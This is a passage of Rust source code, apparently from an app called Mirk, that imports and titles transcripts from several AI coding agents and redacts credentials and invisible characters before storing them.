use crate::agents::{add_claude_bridges, antigravity_chat_of, claude_cloud::bare_id};
use crate::claude_rows::{self, queued_prompt, Rows, TooLarge};
use crate::gentle_reading;
use crate::known_transcripts::{
    without_messages, FileStamp, KnownTranscripts, NoSession, Recalled, StoredAs, TranscriptParser,
    LONG_TRANSCRIPT,
};
use anyhow::{Context, Result};
use mirk_core::estimate_tokens;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use sha2::Digest;
use std::collections::{BTreeSet, HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::sync::Arc;

/// External AI coding tools whose local and cloud transcripts Mirk can discover, index, and hand off across.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ExternalAgentSource {
    Mirk,
    ClaudeCode,
    /// Regular & Cowork/Code Desktop chats of the Claude app (Claude Desktop / claude.ai).
    ClaudeApp,
    Antigravity,
    CodexCli,
    GeminiCli,
    CursorIde,
    OllamaApp,
    MorseApi,
    /// Google Jules cloud sessions. Mirk keeps the chats it has, but reads no new ones.
    JulesCloud,
}

impl ExternalAgentSource {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Mirk => "mirk",
            Self::ClaudeCode => "claude_code",
            Self::ClaudeApp => "claude_app",
            Self::Antigravity => "antigravity",
            Self::CodexCli => "codex_cli",
            Self::GeminiCli => "gemini_cli",
            Self::CursorIde => "cursor_ide",
            Self::OllamaApp => "ollama_app",
            Self::MorseApi => "morse_api",
            Self::JulesCloud => "jules_cloud",
        }
    }

    pub fn display_name(self) -> &'static str {
        match self {
            Self::Mirk => "Mirk",
            Self::ClaudeCode => "Claude Code",
            Self::ClaudeApp => "Claude app",
            Self::Antigravity => "Antigravity",
            Self::CodexCli => "Codex CLI",
            Self::GeminiCli => "Gemini CLI",
            Self::CursorIde => "Cursor",
            Self::OllamaApp => "Ollama",
            Self::MorseApi => "Morse",
            Self::JulesCloud => "Jules",
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ImportedTurn {
    pub role: String,
    pub content: String,
    pub model_hint: Option<String>,
    pub tool_actions: Vec<String>,
    pub timestamp: Option<String>,
    /// Stable per-source message identity (transcript uuid / message id); `None` = derive one
    /// from the content (see [`ImportedAgentSession::assign_missing_keys`]).
    #[serde(default)]
    pub key: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ImportedAgentSession {
    pub source: ExternalAgentSource,
    pub external_session_id: String,
    pub folder: String,
    #[serde(default)]
    pub working_dir: Option<String>,
    pub title: String,
    pub resume_cmd: Option<String>,
    pub subagent_count: usize,
    pub touched_files: Vec<String>,
    pub turns: Vec<ImportedTurn>,
    pub transcript_path: String,
    /// Malformed lines skipped while parsing the transcript.
    #[serde(default)]
    pub bad_lines: usize,
    /// The session was open to another device at some time. It still runs on this computer.
    #[serde(default)]
    pub remote: bool,
    /// The names of this session in Claude's list of remote sessions, without their prefix. It gets
    /// a new one whenever it is opened to another device.
    #[serde(default)]
    pub remote_ids: Vec<String>,
}

/// Compact cross-agent handoff state capsule compiled when transferring an interrupted or
/// quota-exhausted session (e.g., `Claude Code` -> `Gemini` or `Antigravity` -> `ChatGPT`).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct HandoffCapsule {
    pub from_source: String,
    pub to_model_name: String,
    pub to_effort: String,
    pub objective: String,
    pub key_decisions: Vec<String>,
    pub touched_files: Vec<String>,
    pub raw_transcript_tokens: usize,
    pub capsule_tokens: usize,
    pub saved_tokens_pct: f64,
    pub system_handoff_prompt: String,
}

const REDACTED_SECRET: &str = "[REDACTED_SECRET]";

/// Largest transcript file / uploaded payload that will be read into memory (128 MiB).
pub const MAX_TRANSCRIPT_BYTES: usize = 128 * 1024 * 1024;

/// Reads a transcript file with a hard size cap and lossy UTF-8 decoding (a single stray invalid
/// byte must not make the whole transcript unreadable).
fn read_transcript_lossy(path: &Path) -> Result<String> {
    use std::io::Read;
    let file = gentle_reading::open(path)?;
    let len = file.len()?;
    if len > MAX_TRANSCRIPT_BYTES as u64 {
        return Err(TooLarge.into());
    }
    // Re-check while reading: the file may grow between `metadata` and the read.
    let mut buf = Vec::new();
    file.take(MAX_TRANSCRIPT_BYTES as u64 + 1)
        .read_to_end(&mut buf)?;
    if buf.len() > MAX_TRANSCRIPT_BYTES {
        return Err(TooLarge.into());
    }
    Ok(String::from_utf8_lossy(&buf).into_owned())
}

/// Session ids end up in copy-paste shell commands (`claude --resume <id>`): accept only a
/// conservative alphabet.
pub(crate) fn is_safe_resume_id(id: &str) -> bool {
    !id.is_empty()
        && id.len() <= 128
        && id
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
}

/// Redacts credentials before local transcript turns or SDK replies are persisted into
/// Mirk's workspace store:
/// - PEM private-key blocks,
/// - `Authorization: Bearer|Basic <value>` style credentials,
/// - values of sensitive keys (`password=…`, `"api_key": "…"`, `CLIENT_SECRET: …`),
/// - well-known token formats (`sk-…`, `ghp_…`, `github_pat_…`, `glpat-…`, `xox?-…`,
///   `npm_…`, `hf_…`, `pypi-…`, Stripe live keys, `AIza…`, `ya29.…`, `1//0…`,
///   AWS `AKIA…`/`ASIA…` key ids and JWTs),
/// - passwords embedded in URLs (`postgres://user:pass@host/db`),
/// - `Cookie:` / `Set-Cookie:` header values.
///
/// This is a best-effort heuristic filter, not a guarantee: unknown secret formats can still pass.
pub fn redact_sensitive_text(input: &str) -> String {
    let text = redact_pem_private_keys(input);
    let text = redact_url_credentials(&text);
    let text = redact_auth_schemes(&text);
    let text = redact_sensitive_key_values(&text);
    redact_token_literals(&text)
}

/// Text from a tool for showing: no colour codes, no secrets, and nothing that could hide what it
/// really says.
pub(crate) fn plain(text: &str) -> String {
    let text = crate::provider_setup::strip_ansi(text).replace("\r\n", "\n");
    redact_sensitive_text(&visible(&text))
}

/// Makes signs visible that are invisible or turn the reading direction around.
pub(crate) fn visible(text: &str) -> String {
    let sign = |c: char| match c {
        '\n' | '\t' => c,
        // Not U+200C and U+200D: Persian words and many emoji need them.
        '\u{200b}'
        | '\u{200e}'
        | '\u{200f}'
        | '\u{2028}'..='\u{202e}'
        | '\u{2060}'..='\u{2069}'
        | '\u{feff}'
        | '\u{e0000}'..='\u{e007f}' => '\u{fffd}',
        c if c.is_control() => '\u{fffd}',
        c => c,
    };
    text.chars().map(sign).collect()
}

fn is_word_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_' || b == b'-'
}

/// Whether a word can begin at `at`. Dashes before it belong to an option or to a removed line, as in
/// `--password=` and `-API_KEY=`, unless they stand inside of a word.
fn begins_word(text: &[u8], at: usize) -> bool {
    let dashes = text[..at].iter().rev().take_while(|&&b| b == b'-').count();
    let before = text[..at - dashes].last();
    before.is_none_or(|&before| !is_word_byte(before))
}

fn redact_pem_private_keys(input: &str) -> String {
    const BEGIN: &str = "-----BEGIN ";
    const END: &str = "-----END ";
    let mut out = String::with_capacity(input.len());
    let mut rest = input;
    while let Some(start) = rest.find(BEGIN) {
        let label_start = start + BEGIN.len();
        let Some(label_len) = rest[label_start..].find("-----") else {
            break;
        };
        let label = &rest[label_start..label_start + label_len];
        let header_end = label_start + label_len + 5;
        if label.len() > 48 || !label.contains("PRIVATE KEY") {
            out.push_str(&rest[..header_end]);
            rest = &rest[header_end..];
            continue;
        }
        out.push_str(&rest[..start]);
        out.push_str("[REDACTED_PRIVATE_KEY]");
        let tail = &rest[header_end..];
        rest = match tail.find(END) {
            Some(e) => {
                let footer = e + END.len();
                match tail[footer..].find("-----") {
                    Some(f) => &tail[footer + f + 5..],
                    None => "",
                }
            }
            // truncated key: drop everything after the header
            None => "",
        };
    }
    out.push_str(rest);
    out
}

/// `scheme://user:password@host/...`: keep the user name, hide the password.
fn redact_url_credentials(input: &str) -> String {
    let b = input.as_bytes();
    let mut out = String::with_capacity(input.len());
    let mut copied = 0;
    let mut search_from = 0;
    while let Some(rel) = input[search_from..].find("://") {
        let auth_start = search_from + rel + 3;
        search_from = auth_start;
        // the scheme must look like one (`postgres`, `https`, `redis+ssl`, ...)
        let scheme_ok = rel > 0
            && search_from >= 4
            && input[..auth_start - 3]
                .bytes()
                .next_back()
                .is_some_and(|c| c.is_ascii_alphanumeric());
        if !scheme_ok {
            continue;
        }
        let mut end = auth_start;
        while end < b.len() && !b"/?#\"'` \t\r\n<>".contains(&b[end]) {
            end += 1;
        }
        let authority = &input[auth_start..end];
        let Some(at) = authority.rfind('@') else {
            continue;
        };
        let userinfo = &authority[..at];
        let Some(colon) = userinfo.find(':') else {
            continue;
        };
        let password = &userinfo[colon + 1..];
        if password.is_empty() || password.starts_with("[REDACTED") {
            continue;
        }
        let pw_start = auth_start + colon + 1;
        let pw_end = auth_start + at;
        out.push_str(&input[copied..pw_start]);
        out.push_str(REDACTED_SECRET);
        copied = pw_end;
        search_from = end;
    }
    out.push_str(&input[copied..]);
    out
}

/// `Bearer <token>` / `Basic <base64>`: keep the scheme word, hide the credential.
fn redact_auth_schemes(input: &str) -> String {
    let bytes = input.as_bytes();
    let lower = input.to_ascii_lowercase();
    let lower = lower.as_bytes();
    let mut out = String::with_capacity(input.len());
    let mut copied = 0;
    let mut i = 0;
    while i < bytes.len() {
        let scheme_len = ["bearer ", "basic "]
            .iter()
            .find(|kw| lower[i..].starts_with(kw.as_bytes()) && begins_word(bytes, i))
            .map(|kw| kw.len());
        if let Some(len) = scheme_len {
            let mut j = i + len;
            while j < bytes.len() && bytes[j] == b' ' {
                j += 1;
            }
            let value_start = j;
            while j < bytes.len()
                && (bytes[j].is_ascii_alphanumeric() || b"-._~+/=".contains(&bytes[j]))
            {
                j += 1;
            }
            let value = &bytes[value_start..j];
            let has_digit = value.iter().any(u8::is_ascii_digit);
            if (value.len() >= 8 && has_digit) || value.len() >= 24 {
                out.push_str(&input[copied..value_start]);
                out.push_str(REDACTED_SECRET);
                copied = j;
                i = j;
                continue;
            }
        }
        i += 1;
    }
    out.push_str(&input[copied..]);
    out
}

const SENSITIVE_KEY_SUFFIXES: &[&str] = &[
    "password",
    "passwd",
    "passphrase",
    "secret",
    "token",
    "apikey",
    "api_key",
    "api-key",
    "accesskey",
    "access_key",
    "private_key",
    "privatekey",
    "secret_key",
    "client_secret",
    "cookie",
    "credential",
    "credentials",
];

fn looks_like_secret_value(value: &str, quoted: bool) -> bool {
    let v = value.trim();
    if v.chars().count() < 4 || v.starts_with("[REDACTED") {
        return false;
    }
    let lower = v.to_ascii_lowercase();
    if matches!(
        lower.as_str(),
        "null"
            | "none"
            | "nil"
            | "true"
            | "false"
            | "undefined"
            | "string"
            | "required"
            | "optional"
    ) {
        return false;
    }
    // placeholders and references: <token>, ${TOKEN}, {{ secret }}, $TOKEN, %TOKEN%, xxxx, ****
    if v.starts_with(['<', '$', '%', '{']) {
        return false;
    }
    let first = v.chars().next().unwrap_or(' ');
    if v.chars().all(|c| c == first) {
        return false;
    }
    if lower.starts_with("your") || lower.contains("example") || lower.contains("placeholder") {
        return false;
    }
    if quoted {
        return true;
    }
    // unquoted values: only literal-looking secrets, not code expressions like `Token::new()`
    if v.contains(['(', ')']) {
        return false;
    }
    if v.chars().any(|c| c.is_ascii_digit()) {
        return true;
    }
    // A long plain lowercase word after a password-like key (`password: correcthorsebatterystaple`)
    // is a literal secret; identifiers (snake_case, `a.b`, `A::b`, camelCase, `TypeName`) are not.
    v.len() >= 8 && v.bytes().all(|c| c.is_ascii_lowercase())
}

/// `password=…`, `api_key: …`, `"client_secret": "…"`, `TOKEN := "…"`, `secret => '…'`.
fn redact_sensitive_key_values(input: &str) -> String {
    let b = input.as_bytes();
    let n = b.len();
    let mut out = String::with_capacity(n);
    let mut copied = 0;
    let mut i = 0;
    while i < n {
        let starts_key = (b[i].is_ascii_alphabetic() || b[i] == b'_') && begins_word(b, i);
        if !starts_key {
            i += 1;
            continue;
        }
        let mut j = i;
        while j < n && is_word_byte(b[j]) {
            j += 1;
        }
        let key_end = j;
        let key = input[i..key_end].to_ascii_lowercase();
        if !SENSITIVE_KEY_SUFFIXES.iter().any(|s| key.ends_with(s)) {
            i = key_end;
            continue;
        }
        if j < n && (b[j] == b'"' || b[j] == b'\'') {
            j += 1;
        }
        while j < n && (b[j] == b' ' || b[j] == b'\t') {
            j += 1;
        }
        if j >= n || !(b[j] == b':' || b[j] == b'=') {
            i = key_end;
            continue;
        }
        let sep = b[j];
        j += 1;
        if j < n && sep == b'=' && b[j] == b'=' {
            // comparison, not an assignment
            i = key_end;
            continue;
        }
        if j < n && ((sep == b':' && b[j] == b'=') || (sep == b'=' && b[j] == b'>')) {
            j += 1;
        }
        while j < n && (b[j] == b' ' || b[j] == b'\t') {
            j += 1;
        }
        let quote = (j < n && matches!(b[j], b'"' | b'\'' | b'`')).then(|| b[j]);
        let value_start = if quote.is_some() { j + 1 } else { j };
        let mut value_end = value_start;
        match quote {
            Some(q) => {
                while value_end < n && b[value_end] != q && b[value_end] != b'\n' {
                    if b[value_end] == b'\\' {
                        value_end += 1;
                    }
                    value_end += 1;
                }
                value_end = value_end.min(n);
                // an escaped multi-byte char could leave us mid-character
                while !input.is_char_boundary(value_end) {
                    value_end += 1;
                }
            }
            None if key.ends_with("cookie") => {
                // `Cookie: a=1; b=2` / `Set-Cookie: sid=...; HttpOnly`: the whole header value.
                while value_end < n && b[value_end] != b'\n' && b[value_end] != b'\r' {
                    value_end += 1;
                }
            }
            None => {
                while value_end < n
                    && !b[value_end].is_ascii_whitespace()
                    && !b",;&)}]\"'`<>".contains(&b[value_end])
                {
                    value_end += 1;
                }
            }
        }
        let is_cookie_value = key.ends_with("cookie")
            && input[value_start..value_end].trim().len() >= 4
            && !input[value_start..value_end].starts_with("[REDACTED");
        if is_cookie_value
            || looks_like_secret_value(&input[value_start..value_end], quote.is_some())
        {
            out.push_str(&input[copied..value_start]);
            out.push_str(REDACTED_SECRET);
            copied = value_end;
        }
        i = value_end.max(key_end);
    }
    out.push_str(&input[copied..]);
    out
}

/// (prefix, minimum body length, extra body characters besides ASCII alphanumerics)
const TOKEN_PREFIXES: &[(&str, usize, &[u8])] = &[
    ("sk-ant-", 12, b"-_"),
    ("sk-proj-", 12, b"-_"),
    ("sk_morse_", 10, b"-_"),
    ("sk_live_", 12, b""),
    ("sk_test_", 12, b""),
    ("rk_live_", 12, b""),
    ("pk_live_", 12, b""),
    ("sk-", 16, b"-_"),
    ("github_pat_", 20, b"_"),
    ("ghp_", 20, b""),
    ("gho_", 20, b""),
    ("ghu_", 20, b""),
    ("ghs_", 20, b""),
    ("ghr_", 20, b""),
    ("glpat-", 16, b"-_"),
    ("xoxb-", 12, b"-"),
    ("xoxp-", 12, b"-"),
    ("xoxa-", 12, b"-"),
    ("xoxs-", 12, b"-"),
    ("xapp-", 12, b"-"),
    ("npm_", 20, b""),
    ("hf_", 20, b""),
    ("pypi-", 20, b"-_"),
    ("AIza", 24, b"-_"),
    ("ya29.", 20, b".-_"),
    ("1//0", 20, b"-_"),
    ("AKIA", 16, b""),
    ("ASIA", 16, b""),
];

fn secret_literal_end(text: &str, start: usize) -> Option<usize> {
    let b = text.as_bytes();
    let rest = &b[start..];

    // JWT: three base64url segments, header starts with `{"` => `eyJ`
    if rest.starts_with(b"eyJ") {
        let mut j = start;
        while j < b.len() && (is_word_byte(b[j]) || b[j] == b'.') {
            j += 1;
        }
        while j > start && b[j - 1] == b'.' {
            j -= 1;
        }
        let candidate = &text[start..j];
        let segments = candidate.split('.').filter(|s| !s.is_empty()).count();
        if candidate.matches('.').count() >= 2 && segments >= 3 && candidate.len() >= 40 {
            return Some(j);
        }
    }

    for (prefix, min_body, extra) in TOKEN_PREFIXES {
        if !rest.starts_with(prefix.as_bytes()) {
            continue;
        }
        let body_start = start + prefix.len();
        let mut j = body_start;
        while j < b.len() && (b[j].is_ascii_alphanumeric() || extra.contains(&b[j])) {
            j += 1;
        }
        while j > body_start && matches!(b[j - 1], b'.' | b'-' | b'_') {
            j -= 1;
        }
        let body = &b[body_start..j];
        let is_aws = matches!(*prefix, "AKIA" | "ASIA");
        let ok = if is_aws {
            body.len() == 16
                && body
                    .iter()
                    .all(|c| c.is_ascii_uppercase() || c.is_ascii_digit())
                && (j == b.len() || !b[j].is_ascii_alphanumeric())
        } else {
            let mixed =
                body.iter().any(u8::is_ascii_digit) && body.iter().any(u8::is_ascii_alphabetic);
            // OpenAI-style `sk-` keys without any digit still show up; accept a long purely
            // alphabetic body (kebab-case identifiers contain `-` and never qualify).
            let long_alpha =
                *prefix == "sk-" && body.len() >= 20 && body.iter().all(u8::is_ascii_alphabetic);
            body.len() >= *min_body && (mixed || long_alpha)
        };
        if ok {
            return Some(j);
        }
        // a longer, more specific prefix failed (e.g. `sk-ant-`): keep trying shorter ones
    }
    None
}

fn redact_token_literals(input: &str) -> String {
    let b = input.as_bytes();
    let mut out = String::with_capacity(input.len());
    let mut copied = 0;
    let mut i = 0;
    while i < b.len() {
        let is_after_dot = i > 0 && b[i - 1] == b'.';
        if b[i].is_ascii_alphanumeric() && !is_after_dot && begins_word(b, i) {
            if let Some(end) = secret_literal_end(input, i) {
                out.push_str(&input[copied..i]);
                out.push_str(REDACTED_SECRET);
                copied = end;
                i = end;
                continue;
            }
        }
        i += 1;
    }
    out.push_str(&input[copied..]);
    out
}

/// Converts a VS Code `file://` workspace URI into a local path: percent-escapes are decoded
/// (as UTF-8), the leading `/` of POSIX paths is kept, and `file:///C:/x` becomes `C:/x`.
/// Non-file schemes (`vscode-remote://...`) are returned undecoded-as-is minus the scheme.
pub(crate) fn file_uri_to_path(uri: &str) -> String {
    let Some(rest) = uri.strip_prefix("file://") else {
        return percent_decode(uri);
    };
    // `file://host/path` carries an authority; `file:///path` has an empty one.
    let path = match rest.find('/') {
        Some(idx) => &rest[idx..],
        None => rest,
    };
    let decoded = percent_decode(path);
    let b = decoded.as_bytes();
    // `/C:/Users/x` -> `C:/Users/x`
    if b.len() >= 3 && b[0] == b'/' && b[1].is_ascii_alphabetic() && b[2] == b':' {
        return decoded[1..].to_string();
    }
    decoded
}

fn percent_decode(input: &str) -> String {
    let b = input.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        if b[i] == b'%' && i + 2 < b.len() {
            let hi = (b[i + 1] as char).to_digit(16);
            let lo = (b[i + 2] as char).to_digit(16);
            if let (Some(hi), Some(lo)) = (hi, lo) {
                out.push((hi * 16 + lo) as u8);
                i += 3;
                continue;
            }
        }
        out.push(b[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

pub(crate) fn last_path_segment(raw_path: &str) -> Option<String> {
    raw_path
        .trim_end_matches(['/', '\\'])
        .rsplit(['/', '\\'])
        .find(|seg| !seg.is_empty() && !seg.ends_with(':'))
        .map(ToString::to_string)
}

fn looks_like_uuid(s: &str) -> bool {
    let b = s.as_bytes();
    b.len() == 36
        && b.iter().enumerate().all(|(i, c)| match i {
            8 | 13 | 18 | 23 => *c == b'-',
            _ => c.is_ascii_hexdigit(),
        })
}

/// Markers of Claude Code user rows that are slash-command / shell plumbing, not a prompt.
const CLAUDE_PLUMBING_PREFIXES: &[&str] = &[
    "<command-name>",
    "<command-message>",
    "<command-args>",
    "<local-command-stdout>",
    "<local-command-stderr>",
    "<local-command-caveat>",
    "<bash-input>",
    "<bash-stdout>",
    "<bash-stderr>",
    "<system-reminder>",
    // Events the Claude desktop app and background tasks inject as user rows.
    "<task-notification>",
    "<ci-monitor-event>",
    "<side-sessions-event>",
    // The person stopped Claude or refused a tool.
    "[Request interrupted by user",
    "Caveat: The messages below were generated by the user while running local commands",
];

pub(crate) fn is_claude_plumbing(text: &str) -> bool {
    let t = text.trim_start();
    CLAUDE_PLUMBING_PREFIXES.iter().any(|p| t.starts_with(p))
}

/// `/review 123` from the tags in which Claude Code notes a command that the person gave.
fn slash_command(text: &str) -> Option<String> {
    let inside = |tag: &str| {
        let (_, rest) = text.split_once(&format!("<{tag}>"))?;
        Some(rest.split_once(&format!("</{tag}>"))?.0.trim())
    };
    let begins = |tag: &str| text.trim_start().starts_with(tag);
    if !begins("<command-name>") && !begins("<command-message>") {
        return None;
    }
    let name = inside("command-name")?.trim_start_matches('/');
    let args = inside("command-args").unwrap_or_default();
    let command = format!("/{name} {args}");
    (!name.is_empty()).then(|| command.trim_end().to_string())
}

/// Opening lines that frame a prompt rather than say what it is about.
const TITLE_BOILERPLATE_LINES: &[&str] = &[
    "Background (from the session that started this one):",
    "Background:",
    "Context:",
];

/// Prefix of the multi-turn context Mirk itself sends to CLI agents (`build_contextual_prompt`);
/// those sessions come back through the importer and the real request follows the marker.
const MIRK_CONTEXT_PREFIX: &str = "Below are the previous conversation turns in this project.";
const MIRK_NEW_REQUEST_MARKER: &str = "[New request]:";

/// Antigravity writes an attached file as `@[C:\full\path]`. Without those at the start, so that a
/// title begins with words; a message of nothing else is named after its last file.
fn without_mentions(text: &str) -> &str {
    let mut rest = text.trim_start();
    while let Some((path, after)) = rest.strip_prefix("@[").and_then(|r| r.split_once(']')) {
        if after.trim().is_empty() {
            return path.rsplit(['/', '\\']).next().unwrap_or(path);
        }
        rest = after.trim_start();
    }
    rest
}

/// A short, human title for a chat from its first user message: wrapper blocks such as
/// `<session_context>…</session_context>` and Mirk's own replayed context are skipped so the
/// sidebar shows what the person actually asked.
pub(crate) fn title_from_text(text: &str) -> String {
    title_line(text).chars().take(MAX_TITLE_CHARS).collect()
}

/// The title of a new chat from what the person wrote first. A long line ends after a whole word.
pub fn chat_title(text: &str) -> String {
    let line = title_line(text).trim_start_matches(TITLE_SIGNS);
    let words = line.split_whitespace().collect::<Vec<_>>().join(" ");
    if words.chars().count() <= MAX_TITLE_CHARS {
        return words;
    }
    let start: String = words.chars().take(MAX_TITLE_CHARS - 1).collect();
    let whole = start.rsplit_once(' ').map(|(whole, _)| whole);
    // One endless word, such as a path, is cut where it is.
    let whole = whole.filter(|whole| whole.chars().count() > MAX_TITLE_CHARS / 2);
    let whole = whole
        .unwrap_or(&start)
        .trim_end_matches([',', '.', ':', ';', ' ']);
    format!("{whole}…")
}

const MAX_TITLE_CHARS: usize = 60;
/// What Markdown puts before a line.
const TITLE_SIGNS: [char; 5] = ['#', '>', '*', '-', ' '];

fn title_line(text: &str) -> &str {
    let mut body = without_mentions(text);
    if body.starts_with(MIRK_CONTEXT_PREFIX) {
        if let Some(i) = body.rfind(MIRK_NEW_REQUEST_MARKER) {
            body = &body[i + MIRK_NEW_REQUEST_MARKER.len()..];
        }
    }
    for _ in 0..8 {
        let t = body.trim_start();
        let Some(after_lt) = t.strip_prefix('<') else {
            break;
        };
        let name: String = after_lt
            .chars()
            .take_while(|c| c.is_ascii_alphanumeric() || *c == '-' || *c == '_')
            .collect();
        let Some(open_end) = t.find('>') else { break };
        let close = format!("</{name}>");
        let Some(close_at) = (!name.is_empty()).then(|| t.find(&close)).flatten() else {
            break;
        };
        let rest = &t[close_at + close.len()..];
        body = if rest.trim().is_empty() {
            // The message is only this block (a paste, say): title it from its contents.
            t.get(open_end + 1..close_at).unwrap_or("")
        } else {
            rest
        };
    }
    let lines = body.lines().map(str::trim);
    let mut lines = lines.filter(|l| !l.is_empty() && !TITLE_BOILERPLATE_LINES.contains(l));
    let first = lines.clone().next().unwrap_or("");
    // A line of signs alone, such as `---`, says nothing.
    lines
        .find(|l| !l.trim_start_matches(TITLE_SIGNS).is_empty())
        .unwrap_or(first)
}

pub(crate) fn dedup_keep_order(items: Vec<String>) -> Vec<String> {
    let mut seen = BTreeSet::new();
    items
        .into_iter()
        .filter(|i| seen.insert(i.clone()))
        .collect()
}

fn add_remote_ids(known: &mut Vec<String>, more: impl IntoIterator<Item = String>) {
    for id in more {
        if !known.contains(&id) {
            known.push(id);
        }
    }
}

/// One Claude Code transcript row that survived filtering, before API-response merging.
struct ClaudeItem {
    role: &'static str,
    text: Vec<String>,
    tools: Vec<String>,
    model: Option<String>,
    timestamp: Option<String>,
    key: Option<String>,
}

/// Parses a Claude Code `~/.claude/projects/<project-slug>/<session-uuid>.jsonl` transcript file
/// and inspects optional sibling `<session-uuid>/subagents/agent-*.jsonl` files.
pub fn parse_claude_code_jsonl_file(path: &Path) -> Result<Option<ImportedAgentSession>> {
    Ok(Some(read_claude_code_jsonl_file(path)?).filter(is_new_conversation))
}

/// Whether a Claude Code session has messages that no chat of Mirk has.
fn is_new_conversation(session: &ImportedAgentSession) -> bool {
    // A chat's own Claude session is linked to it; only runs outside of one are left out here.
    let first = session.turns.iter().find(|t| t.role == "user");
    let is_run = first.is_some_and(|t| is_run_outside_chats(&t.content));
    !session.turns.is_empty() && !is_run
}

/// Like [`parse_claude_code_jsonl_file`], but also returns a session that Mirk began and one without
/// messages. Only a file that cannot be read is an error.
pub fn read_claude_code_jsonl_file(path: &Path) -> Result<ImportedAgentSession> {
    let failed = || format!("Failed reading Claude Code transcript {path:?}");
    let file = gentle_reading::open(path).with_context(failed)?;
    let file = std::io::BufReader::with_capacity(1 << 20, file);
    let rows = claude_rows::read(file, MAX_TRANSCRIPT_BYTES).with_context(failed)?;
    Ok(claude_code_session(path, rows, true))
}

/// How much is read to find the last messages of a long transcript: the second part if the first one
/// has none, because a tool printed so much.
const END_BYTES: [u64; 2] = [256 << 10, 2 << 20];
/// The same to find the place up to which a chat has the messages. One picture can take a megabyte.
const NEWS_BYTES: [u64; 3] = [256 << 10, 2 << 20, 16 << 20];
/// How much of a transcript is read in a second, as long as nobody has measured it.
const USUAL_SPEED: u64 = 32 << 20;

/// How long reading a transcript of this size probably takes.
fn usual_cost(len: u64) -> std::time::Duration {
    std::time::Duration::from_secs(len) / USUAL_SPEED as u32
}

/// The last messages of a Claude Code transcript, to compare them with those that are stored. The
/// rest of the file is not read, so the title is empty unless the end tells it. `None`: this part
/// holds no message that can be recognized. `title`: the one that the chat has from the transcript.
pub fn read_claude_code_end(
    path: &Path,
    title: Option<&str>,
) -> Result<Option<ImportedAgentSession>> {
    for length in END_BYTES {
        let Some(end) = claude_code_end(path, length)? else {
            continue;
        };
        if end.session.turns.iter().any(|turn| turn.key.is_none()) {
            return Ok(None);
        }
        return end.with_sure_title(path, title).map(Some);
    }
    Ok(None)
}

/// The last messages of a Claude Code transcript, beginning with one that the chat has. So all that is new is among them, however long the transcript is.
/// `None`: there is no such place near the end, and the transcript has to be read as a whole.
/// `title`: the one that the chat has from the transcript.
pub fn read_claude_code_news(
    path: &Path,
    title: Option<&str>,
    is_known: impl Fn(&ImportedTurn) -> bool,
) -> Result<Option<ImportedAgentSession>> {
    for length in NEWS_BYTES {
        let Some(end) = claude_code_end(path, length)? else {
            continue;
        };
        let turns = &end.session.turns;
        if turns.iter().any(|turn| turn.key.is_none()) {
            return Ok(None);
        }
        if end.has_loose_branch || !turns.first().is_some_and(&is_known) {
            continue;
        }
        return end.with_sure_title(path, title).map(Some);
    }
    Ok(None)
}

struct ClaudeEnd {
    session: ImportedAgentSession,
    /// Messages go on from others that are before this part. Some of them may have been taken back,
    /// which this part cannot tell.
    has_loose_branch: bool,
    /// The title is from the model, and the person may have given another one in so many bytes
    /// before this part.
    unsure_title: Option<u64>,
}

impl ClaudeEnd {
    /// The session, without the title of the model if the person has given it another one before.
    /// `known`: the title that the chat has.
    fn with_sure_title(self, path: &Path, known: Option<&str>) -> Result<ImportedAgentSession> {
        let mut session = self.session;
        if let Some(before) = self.unsure_title {
            let is_new = known != Some(session.title.as_str());
            if is_new && has_name_before(path, before)? {
                session.title.clear();
            }
        }
        Ok(session)
    }
}

/// Whether the person named the session in so many bytes at the beginning.
fn has_name_before(path: &Path, length: u64) -> Result<bool> {
    use std::io::Read;
    const NAME: &[u8] = b"\"custom-title\"";
    let mut file = gentle_reading::open(path)?.take(length);
    let mut part = Vec::new();
    loop {
        // The word may be cut in two.
        let kept = part.len().saturating_sub(NAME.len());
        part.drain(..kept);
        if file.by_ref().take(1 << 20).read_to_end(&mut part)? == 0 {
            return Ok(false);
        }
        if part.windows(NAME.len()).any(|word| word == NAME) {
            return Ok(true);
        }
    }
}

/// The messages in so many bytes at the end. `None`: there is not one.
fn claude_code_end(path: &Path, length: u64) -> Result<Option<ClaudeEnd>> {
    use std::io::Read;
    let mut file = gentle_reading::open(path)?;
    let before = file.len()?.saturating_sub(length);
    let is_cut = file.skip_to_end(length)?;
    let mut text = Vec::new();
    file.take(length).read_to_end(&mut text)?;
    let first_line = match text.iter().position(|b| *b == b'\n') {
        _ if !is_cut => 0,
        Some(end) => end + 1,
        None => return Ok(None),
    };
    let rows = claude_rows::read(&text[first_line..], MAX_TRANSCRIPT_BYTES)?;
    let has_title = |kinds: &[&str]| {
        let mut all = rows.rows.iter().filter_map(|row| row["type"].as_str());
        all.any(|kind| kinds.contains(&kind))
    };
    let (is_named, is_titled) = (
        has_title(&["custom-title"]),
        has_title(&["ai-title", "summary"]),
    );
    let known: HashSet<&str> = rows
        .rows
        .iter()
        .filter_map(|r| r["uuid"].as_str())
        .collect();
    let is_loose = |row: &&Value| {
        // That of a compaction is often one that was never written. What may have been taken back
        // before it is not known to the caller then.
        let parent = row["parentUuid"].as_str();
        row["isSidechain"] != true && parent.is_some_and(|parent| !known.contains(parent))
    };
    let has_loose_branch = is_cut && rows.rows.iter().filter(is_loose).count() > 1;
    let name = rows.rows.iter().rev().find(|row| {
        let id = path.file_stem().and_then(|stem| stem.to_str());
        row["type"] == "custom-title" && row["sessionId"].as_str() == id
    });
    let name = name.map(|row| row["customTitle"].as_str().unwrap_or("").trim().to_string());
    let mut session = claude_code_session(path, rows, true);
    // An answer stands in several rows, and some of them may be before the cut.
    if is_cut && session.turns.first().is_some_and(|t| t.role != "user") {
        session.turns.remove(0);
    }
